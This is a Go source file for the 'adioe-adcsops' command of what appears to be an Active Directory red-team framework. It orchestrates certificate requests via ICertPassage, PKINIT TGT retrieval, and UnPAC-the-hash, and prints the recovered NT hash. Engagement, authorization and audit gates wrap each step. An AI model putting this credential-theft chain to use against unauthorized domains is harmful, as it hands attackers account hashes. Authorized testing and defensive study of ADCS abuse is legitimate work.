// Package adcsops implements the adioe-adcsops CLI: ADCS enumeration, certificate
// request via ICertPassage, PKINIT TGT retrieval + UnPAC-the-hash, and the
// end-to-end certificate chain. All capabilities run through the operate
// policy/audit envelope.
package adcsops

import (
	"flag"
	"fmt"
	"io"
	"os"
	"strings"

	"github.com/Ganron007/AD-IOE/internal/adapters/kerberos"
	"github.com/Ganron007/AD-IOE/internal/adapters/rpc"
	"github.com/Ganron007/AD-IOE/internal/cli"
	"github.com/Ganron007/AD-IOE/internal/core/model"
	"github.com/Ganron007/AD-IOE/internal/core/policy"
	corews "github.com/Ganron007/AD-IOE/internal/core/workspace"
	"github.com/Ganron007/AD-IOE/internal/packs/operate/internal/oprun"
)

func Run(args []string, stdout, stderr io.Writer) int {
	rest, ok := cli.PrepareGlobalArgs(args, stderr)
	if !ok {
		return cli.ExitUsage
	}
	args = rest
	if len(args) == 0 {
		usage(stderr)
		return cli.ExitUsage
	}
	switch args[0] {
	case "enum":
		return runADCSInventory(args[1:], false, stdout, stderr)
	case "posture":
		return runADCSInventory(args[1:], true, stdout, stderr)
	case "request":
		return runRequest(args[1:], stdout, stderr)
	case "pkinit":
		return runPKINIT(args[1:], stdout, stderr)
	case "chain":
		return runChain(args[1:], stdout, stderr)
	case "version", "--version", "-v":
		fmt.Fprintf(stdout, "adioe-adcsops %s\n", cli.Version)
		return cli.ExitOK
	case "help", "-h", "--help":
		usage(stdout)
		return cli.ExitOK
	default:
		fmt.Fprintf(stderr, "unknown command %q\n\n", args[0])
		usage(stderr)
		return cli.ExitUsage
	}
}

func usage(w io.Writer) {
	fmt.Fprint(w, `adioe-adcsops — ADCS operations (operate; engagement workspace required)

Usage:
  adioe-adcsops enum    [flags] --dc <host>
  adioe-adcsops posture [flags] --dc <host>
  adioe-adcsops request [flags] --dc <host> --ca <CA> --template <T> --cert-out <f> --key-out <f>
  adioe-adcsops pkinit  [flags] --dc <host> (--cert <f> --key <f> | --pfx <f> [--pfx-password <pw>])
  adioe-adcsops chain   [flags] --dc <host> --ca <CA> --template <T> --cert-out <f> --key-out <f>
  adioe-adcsops version

Common flags: -w/--workspace <engagement>, --authorized, --dry-run, --dc <host>,
  -u/-p/-d/-H auth flags, --realm <REALM>, --json.
Exit codes: 0 ok, 1 error, 2 usage, 3 policy denied, 4 verification failed.
`)
}

func newFlagSet(name, usageLine string, stderr io.Writer) *flag.FlagSet {
	fs := flag.NewFlagSet(name, flag.ContinueOnError)
	fs.SetOutput(stderr)
	fs.Usage = func() { fmt.Fprintln(stderr, usageLine) }
	return fs
}

type common struct {
	auth                                         cli.AuthFlags
	wsDir                                        string
	authorized                                   bool
	dryRun                                       bool
	confirmed                                    bool
	realm                                        string
	port                                         int
	jsonOut                                      bool
	ca, template, certOut, keyOut, certIn, keyIn string
}

func register(fs *flag.FlagSet, c *common) {
	c.auth.Register(fs)
	fs.StringVar(&c.wsDir, "workspace", "", "engagement workspace directory")
	fs.StringVar(&c.wsDir, "w", "", "engagement workspace directory (alias)")
	fs.BoolVar(&c.authorized, "authorized", false, "explicit authorization")
	fs.BoolVar(&c.dryRun, "dry-run", false, "policy gate + audit only, no network I/O")
	fs.BoolVar(&c.confirmed, "confirm", false, "confirm destructive action")
	fs.StringVar(&c.realm, "realm", "", "Kerberos realm (default upper(domain))")
	fs.IntVar(&c.port, "port", 0, "SMB port for ICertPassage (default 445)")
	fs.BoolVar(&c.jsonOut, "json", false, "JSON output")
	fs.StringVar(&c.ca, "ca", "", "CA name")
	fs.StringVar(&c.template, "template", "", "certificate template name")
	fs.StringVar(&c.certOut, "cert-out", "", "output certificate PEM path")
	fs.StringVar(&c.keyOut, "key-out", "", "output private key PEM path")
	fs.StringVar(&c.certIn, "cert", "", "certificate PEM path")
	fs.StringVar(&c.keyIn, "key", "", "private key PEM path")
}

func applyCertRequestPinning(opts *rpc.CertRequestOptions, auth cli.AuthFlags, approved []policy.Endpoint, host string, reqPort int) error {
	pinned, ok := policy.FirstApprovedEndpoint(approved, host, reqPort)
	if !ok {
		return fmt.Errorf("policy allowed target but returned no pinned endpoint")
	}
	pinnedKDC, pinnedRealms, err := pinnedKerberosFor(auth, approved, host)
	if err != nil {
		return err
	}
	opts.Host = pinned.DialHost()
	opts.KDC = pinnedKDC
	opts.RealmKDCs = pinnedRealms
	return nil
}

func ldapEndpoint(host string, port int, useLDAPS bool) policy.Endpoint {
	if port == 0 {
		if useLDAPS {
			port = 636
		} else {
			port = 389
		}
	}
	return policy.Endpoint{Host: host, Port: port}
}

func ldapDialHost(approved []policy.Endpoint, fallback string, auth cli.AuthFlags) string {
	if (auth.LDAPS || auth.StartTLS) && !auth.Insecure {
		return ""
	}
	if len(approved) == 0 {
		return ""
	}
	if approved[0].DialHost() == fallback {
		return ""
	}
	return approved[0].DialHost()
}

func tcpEndpoint(host string, port int, defaultPort int) policy.Endpoint {
	if port == 0 {
		port = defaultPort
	}
	return policy.Endpoint{Host: host, Port: port}
}

func (c *common) realmValue() string {
	if strings.TrimSpace(c.realm) != "" {
		return strings.ToUpper(strings.TrimSpace(c.realm))
	}
	return strings.ToUpper(strings.TrimSpace(c.auth.Domain))
}

func authRealmKDCs(a cli.AuthFlags) map[string]string {
	if len(a.RealmKDCs) == 0 {
		return nil
	}
	out := make(map[string]string, len(a.RealmKDCs))
	for realm, kdc := range a.RealmKDCs {
		out[strings.ToUpper(strings.TrimSpace(realm))] = strings.TrimSpace(kdc)
	}
	return out
}

func logicalKDCHost(a cli.AuthFlags, fallback string) string {
	if host := strings.TrimSpace(a.DC); host != "" {
		return host
	}
	return strings.TrimSpace(fallback)
}

func kerberosEndpointsFor(a cli.AuthFlags, fallback string) []policy.Endpoint {
	if !a.Kerberos {
		return nil
	}
	return policy.KerberosKDCEndpoints(logicalKDCHost(a, fallback), authRealmKDCs(a))
}

func pinnedKerberosFor(a cli.AuthFlags, approved []policy.Endpoint, fallback string) (string, map[string]string, error) {
	realms := authRealmKDCs(a)
	if !a.Kerberos {
		return strings.TrimSpace(a.DC), realms, nil
	}
	binding, err := policy.PinKerberosKDC(approved, logicalKDCHost(a, fallback), realms)
	if err != nil {
		return "", nil, err
	}
	return binding.Home, binding.Realms, nil
}

func capFor(id, summary, risk string, mutation model.Mutation) policy.Capability {
	return policy.Capability{ID: id, Tool: "adioe-adcsops", Pillar: policy.PillarOperate, Summary: summary, Mutation: mutation, TargetKinds: []string{"ldap", "smb", "kdc"}, RequiresEngagement: true, RequiresScope: true, Risk: risk}
}

// saveVaultSecrets is a test seam for the vault.save operation; production
// always uses cli.SaveVaultSecrets, which prompts for the passphrase once.
var saveVaultSecrets = cli.SaveVaultSecrets

func saveADCSVaultSecrets(w *corews.Workspace, entries map[string][]byte, stderr io.Writer) ([]string, error) {
	if len(entries) == 0 {
		return nil, nil
	}
	if w == nil {
		return nil, fmt.Errorf("vault: workspace is required")
	}
	path, err := saveVaultSecrets(w, entries, stderr)
	if err != nil {
		return nil, fmt.Errorf("vault: %w", err)
	}
	return []string{path}, nil
}

func readADCSSecretFile(path string) ([]byte, error) {
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil, fmt.Errorf("vault: read %s: %w", path, err)
	}
	return raw, nil
}

// requestSecretEntries collects the cert and key from one certificate request
// into a single vault batch.
func requestSecretEntries(certPath, keyPath string) (map[string][]byte, error) {
	entries := make(map[string][]byte, 2)
	for _, item := range []struct{ key, path string }{
		{"adcsops/request.cert", certPath},
		{"adcsops/request.key", keyPath},
	} {
		raw, err := readADCSSecretFile(item.path)
		if err != nil {
			return nil, err
		}
		entries[item.key] = raw
	}
	return entries, nil
}

// pkinitSecretEntries collects the PKINIT NT hash and optional ccache into a
// single vault batch.
func pkinitSecretEntries(ntHash, ccachePath string) (map[string][]byte, error) {
	entries := map[string][]byte{"adcsops/pkinit.nt_hash": []byte(ntHash + "\n")}
	if strings.TrimSpace(ccachePath) != "" {
		raw, err := readADCSSecretFile(ccachePath)
		if err != nil {
			return nil, err
		}
		entries["adcsops/pkinit.ccache"] = raw
	}
	return entries, nil
}

// chainSecretEntries collects the chain cert, key, NT hash and optional ccache
// into a single vault batch.
func chainSecretEntries(certPath, keyPath, ntHash, ccachePath string) (map[string][]byte, error) {
	entries := map[string][]byte{"adcsops/chain.nt_hash": []byte(ntHash + "\n")}
	for _, item := range []struct{ key, path string }{
		{"adcsops/chain.cert", certPath},
		{"adcsops/chain.key", keyPath},
	} {
		raw, err := readADCSSecretFile(item.path)
		if err != nil {
			return nil, err
		}
		entries[item.key] = raw
	}
	if strings.TrimSpace(ccachePath) != "" {
		raw, err := readADCSSecretFile(ccachePath)
		if err != nil {
			return nil, err
		}
		entries["adcsops/chain.ccache"] = raw
	}
	return entries, nil
}

func runRequest(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("request", "usage: adioe-adcsops request [flags] --dc <host> --ca <CA> --template <T> --cert-out <f> --key-out <f>", stderr)
	var c common
	register(fs, &c)
	cn := fs.String("cn", "", "subject common name (default username)")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(c.auth.DC) == "" || strings.TrimSpace(c.ca) == "" || strings.TrimSpace(c.template) == "" || strings.TrimSpace(c.certOut) == "" || strings.TrimSpace(c.keyOut) == "" {
		fmt.Fprintln(stderr, "error: --dc, --ca, --template, --cert-out and --key-out are required")
		return cli.ExitUsage
	}
	host := strings.TrimSpace(c.auth.DC)
	reqPort := c.port
	if reqPort == 0 {
		reqPort = 445
	}
	opts := rpc.CertRequestOptions{Host: host, Port: reqPort, Domain: c.auth.Domain, User: c.auth.User, Password: c.auth.Password, Hashes: c.auth.Hashes, Kerberos: c.auth.Kerberos, KDC: c.auth.DC, Realm: c.realmValue(), CCache: c.auth.CCache, Kirbi: c.auth.Kirbi, Keytab: c.auth.Keytab, AESKey: c.auth.AESKey, SPN: c.auth.SPN, ServerName: host, RealmKDCs: authRealmKDCs(c.auth), CAName: c.ca, Template: c.template, CommonName: *cn, OutCertPath: c.certOut, OutKeyPath: c.keyOut}
	endpoints := []policy.Endpoint{tcpEndpoint(host, reqPort, 445)}
	endpoints = append(endpoints, kerberosEndpointsFor(c.auth, host)...)
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capFor("operate.adcsops.request", "Request a certificate via ICertPassage", "high", model.MutationWrite),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Targets: []string{host},
		Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		if err := applyCertRequestPinning(&opts, c.auth, approved, host, reqPort); err != nil {
			return "", nil, err
		}
		if _, err := rpc.RequestCertificate(opts); err != nil {
			return "", nil, err
		}
		artifacts := []string{c.certOut, c.keyOut}
		if cli.ActiveGlobal().SaveSecrets {
			entries, err := requestSecretEntries(c.certOut, c.keyOut)
			if err != nil {
				return "", artifacts, err
			}
			vaultArtifacts, verr := saveADCSVaultSecrets(w, entries, stderr)
			if verr != nil {
				return "", artifacts, verr
			}
			artifacts = append(artifacts, vaultArtifacts...)
		}
		return fmt.Sprintf("certificate written to %s (key %s)", c.certOut, c.keyOut), artifacts, nil
	})
}

func runPKINIT(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("pkinit", "usage: adioe-adcsops pkinit [flags] --dc <host> --cert <f> --key <f>", stderr)
	var c common
	register(fs, &c)
	out := fs.String("out", "", "save TGT ccache")
	fs.StringVar(out, "o", "", "save TGT ccache (alias)")
	pfx := fs.String("pfx", "", "PKCS#12/PFX certificate bundle")
	pfxPassword := fs.String("pfx-password", "", "PFX password")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(c.auth.DC) == "" {
		fmt.Fprintln(stderr, "error: --dc is required")
		return cli.ExitUsage
	}
	if strings.TrimSpace(*pfx) == "" && (strings.TrimSpace(c.certIn) == "" || strings.TrimSpace(c.keyIn) == "") {
		fmt.Fprintln(stderr, "error: --cert and --key, or --pfx, are required")
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.User) == "" || c.realmValue() == "" {
		fmt.Fprintln(stderr, "error: -u/--user and realm (-d/--domain or --realm) are required")
		return cli.ExitUsage
	}
	host := strings.TrimSpace(c.auth.DC)
	opts := kerberos.PKINITOptions{
		Username: c.auth.User, Realm: c.realmValue(), KDC: host,
		CertPath: c.certIn, KeyPath: c.keyIn, PFXPath: *pfx, PFXPassword: *pfxPassword, OutCCache: *out,
		KDCCertPath: c.auth.PKINITKDCCert, KDCAnchorPaths: []string(c.auth.PKINITCAs), InsecureSkipKDCVerification: c.auth.PKINITInsecure,
	}
	var realmKDCs map[string]string
	if c.auth.Kerberos {
		realmKDCs = authRealmKDCs(c.auth)
	}
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capFor("operate.adcsops.pkinit", "Obtain a TGT via PKINIT and unhide the NT hash", "high", model.MutationWrite),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Targets: []string{host},
		Endpoints: policy.KerberosKDCEndpoints(host, realmKDCs), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		kdcEndpoint, ok := policy.FirstApprovedEndpoint(approved, host, 88)
		if !ok {
			return "", nil, fmt.Errorf("policy allowed target but returned no pinned KDC endpoint")
		}
		opts.KDC = kdcEndpoint.DialHost()
		hash, err := kerberos.PKINITGetTGT(opts)
		if err != nil {
			return "", nil, err
		}
		fmt.Fprintf(stdout, "nt_hash: %s\n", hash)
		var artifacts []string
		if strings.TrimSpace(*out) != "" {
			artifacts = append(artifacts, *out)
		}
		if cli.ActiveGlobal().SaveSecrets {
			entries, err := pkinitSecretEntries(hash, *out)
			if err != nil {
				return "", artifacts, err
			}
			vaultArtifacts, verr := saveADCSVaultSecrets(w, entries, stderr)
			if verr != nil {
				return "", artifacts, verr
			}
			artifacts = append(artifacts, vaultArtifacts...)
		}
		return fmt.Sprintf("PKINIT TGT obtained for %s@%s (NT hash printed to stdout)", c.auth.User, c.realmValue()), artifacts, nil
	})
}

func runChain(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("chain", "usage: adioe-adcsops chain [flags] --dc <host> --ca <CA> --template <T> --cert-out <f> --key-out <f>", stderr)
	var c common
	register(fs, &c)
	cn := fs.String("cn", "", "subject common name (default username)")
	out := fs.String("out", "", "save TGT ccache")
	fs.StringVar(out, "o", "", "save TGT ccache (alias)")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(c.auth.DC) == "" || strings.TrimSpace(c.ca) == "" || strings.TrimSpace(c.template) == "" || strings.TrimSpace(c.certOut) == "" || strings.TrimSpace(c.keyOut) == "" {
		fmt.Fprintln(stderr, "error: --dc, --ca, --template, --cert-out and --key-out are required")
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.User) == "" || c.realmValue() == "" {
		fmt.Fprintln(stderr, "error: -u/--user and realm (-d/--domain or --realm) are required")
		return cli.ExitUsage
	}
	host := strings.TrimSpace(c.auth.DC)
	reqPort := c.port
	if reqPort == 0 {
		reqPort = 445
	}
	reqOpts := rpc.CertRequestOptions{Host: host, Port: reqPort, Domain: c.auth.Domain, User: c.auth.User, Password: c.auth.Password, Hashes: c.auth.Hashes, Kerberos: c.auth.Kerberos, KDC: c.auth.DC, Realm: c.realmValue(), CCache: c.auth.CCache, Kirbi: c.auth.Kirbi, Keytab: c.auth.Keytab, AESKey: c.auth.AESKey, SPN: c.auth.SPN, ServerName: host, RealmKDCs: authRealmKDCs(c.auth), CAName: c.ca, Template: c.template, CommonName: *cn, OutCertPath: c.certOut, OutKeyPath: c.keyOut}
	pkOpts := kerberos.PKINITOptions{
		Username: c.auth.User, Realm: c.realmValue(), KDC: host,
		CertPath: c.certOut, KeyPath: c.keyOut, OutCCache: *out,
		KDCCertPath: c.auth.PKINITKDCCert, KDCAnchorPaths: []string(c.auth.PKINITCAs), InsecureSkipKDCVerification: c.auth.PKINITInsecure,
	}
	realmKDCs := map[string]string(nil)
	if c.auth.Kerberos {
		realmKDCs = authRealmKDCs(c.auth)
	}
	endpoints := []policy.Endpoint{tcpEndpoint(host, reqPort, 445)}
	endpoints = append(endpoints, policy.KerberosKDCEndpoints(host, realmKDCs)...)
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capFor("operate.adcsops.chain", "Certificate request -> PKINIT TGT -> UnPAC-the-hash chain", "high", model.MutationWrite),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Targets: []string{host},
		Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		pinnedReq, ok := policy.FirstApprovedEndpoint(approved, host, reqPort)
		if !ok {
			return "", nil, fmt.Errorf("policy allowed target but returned no pinned endpoint")
		}
		binding, berr := policy.PinKerberosKDC(approved, host, realmKDCs)
		if berr != nil {
			return "", nil, berr
		}
		reqOpts.Host = pinnedReq.DialHost()
		reqOpts.KDC = binding.Home
		reqOpts.RealmKDCs = binding.Realms
		pkOpts.KDC = binding.Home
		if _, err := rpc.RequestCertificate(reqOpts); err != nil {
			return "", nil, err
		}
		hash, err := kerberos.PKINITGetTGT(pkOpts)
		if err != nil {
			return "", []string{c.certOut, c.keyOut}, err
		}
		fmt.Fprintf(stdout, "nt_hash: %s\n", hash)
		artifacts := []string{c.certOut, c.keyOut}
		if strings.TrimSpace(*out) != "" {
			artifacts = append(artifacts, *out)
		}
		if cli.ActiveGlobal().SaveSecrets {
			entries, err := chainSecretEntries(c.certOut, c.keyOut, hash, *out)
			if err != nil {
				return "", artifacts, err
			}
			vaultArtifacts, verr := saveADCSVaultSecrets(w, entries, stderr)
			if verr != nil {
				return "", artifacts, verr
			}
			artifacts = append(artifacts, vaultArtifacts...)
		}
		return fmt.Sprintf("ADCS chain completed for %s@%s (NT hash printed to stdout)", c.auth.User, c.realmValue()), artifacts, nil
	})
}
